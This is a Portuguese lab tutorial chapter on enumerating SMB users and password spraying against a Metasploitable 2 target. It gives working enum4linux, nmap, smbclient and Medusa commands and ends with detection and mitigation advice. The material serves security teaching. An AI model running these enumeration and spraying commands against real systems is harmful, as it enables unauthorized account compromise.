# 04 — Cenário 3: enumeração de usuários e password spraying em SMB

## A vulnerabilidade

Bloquear a conta após algumas falhas é uma defesa comum — e o password
spraying nasceu para contorná-la. Em vez de testar mil senhas contra um
usuário (o que dispara o bloqueio), o atacante testa **uma senha provável
contra mil usuários**, depois outra senha, com pausas entre as rodadas. Cada
conta vê pouquíssimas falhas, mas a probabilidade de alguma conta usar
`Empresa@2026` ou `123456` é alta em ambientes sem política de senhas.

Para isso, o atacante primeiro precisa da lista de usuários. No Samba antigo
do Metasploitable 2, a enumeração anônima entrega essa lista de graça.

## Passo 1 — Enumerar usuários

```bash
enum4linux -U "$IP_ALVO"
# ou, via Nmap:
nmap --script smb-enum-users -p 445 "$IP_ALVO"
# e para ver os compartilhamentos:
smbclient -L "$IP_ALVO" -N
```

O resultado típico expõe as contas de sistema do laboratório: `msfadmin`,
`user`, `postgres`, `sys`, `klog` e `service`. Elas foram registradas em
`wordlists/users-lab.txt` (com `admin`, do DVWA, para os outros cenários).

Só a enumeração já é um achado: um serviço que lista usuários para quem não se
autenticou entrega metade do trabalho do atacante.

## Passo 2 — Password spraying com o Medusa

Cada rodada testa **uma** senha contra **todos** os usuários, com poucas
threads e pausa entre rodadas para respeitar a janela de bloqueio:

```bash
medusa -h 192.168.56.101 -U wordlists/users-lab.txt -p 'password' \
  -M smbnt -t 2 -O evidencias/medusa-smb.log
# pausa, próxima senha: 123456, depois empresa@2026, depois msfadmin
```

O script do projeto organiza as rodadas a partir de
`wordlists/spraying-lab.txt` (4 senhas prováveis), com 30 segundos de pausa
entre elas:

```bash
./scripts/medusa_smb_spraying.sh
CONFIRMO_LAB=sim ./scripts/medusa_smb_spraying.sh --executar
```

| Opção | Significado |
|---|---|
| `-U` | Arquivo com a lista de usuários enumerados |
| `-p` | Uma única senha por rodada (a essência do spraying) |
| `-M smbnt` | Módulo SMB/NetBIOS (portas 139/445) |
| `-t 2` | Pouco paralelismo: discrição e respeito ao bloqueio |

## Resultado esperado e validação

As três primeiras senhas (`password`, `123456`, `empresa@2026`) não abrem
nenhuma conta — o que já mostra que spraying depende de senhas fracas
existirem. A quarta, `msfadmin`, acerta a conta de mesmo nome, porque no
laboratório a senha padrão é igual ao usuário. Validação:

```bash
smbclient -L 192.168.56.101 -U msfadmin
# informa a senha encontrada e lista os compartilhamentos autenticado
```

Um teste complementar rápido é o `-e ns` do Medusa, que verifica senha vazia
(`n`) e senha igual ao usuário (`s`) — as duas verificações que qualquer
auditoria faz primeiro:

```bash
medusa -h 192.168.56.101 -U wordlists/users-lab.txt -e ns -M smbnt -t 2
```

## O que isso ensina

- Bloqueio por conta, sozinho, não basta: ele não enxerga o spraying. A
  detecção precisa olhar o **IP de origem testando muitos usuários**, como
  faz o analisador de logs deste projeto.
- Enumeração anônima de usuários deve ser desligada (`restrict anonymous = 2`
  no Samba).
- Senha igual ao nome da conta e senhas sazonais (`Empresa@2026`) são os
  primeiros palpites de qualquer spraying; política de senhas precisa barrar
  esses padrões no cadastro.

Mitigações completas em [05-mitigacao-e-deteccao.md](05-mitigacao-e-deteccao.md).
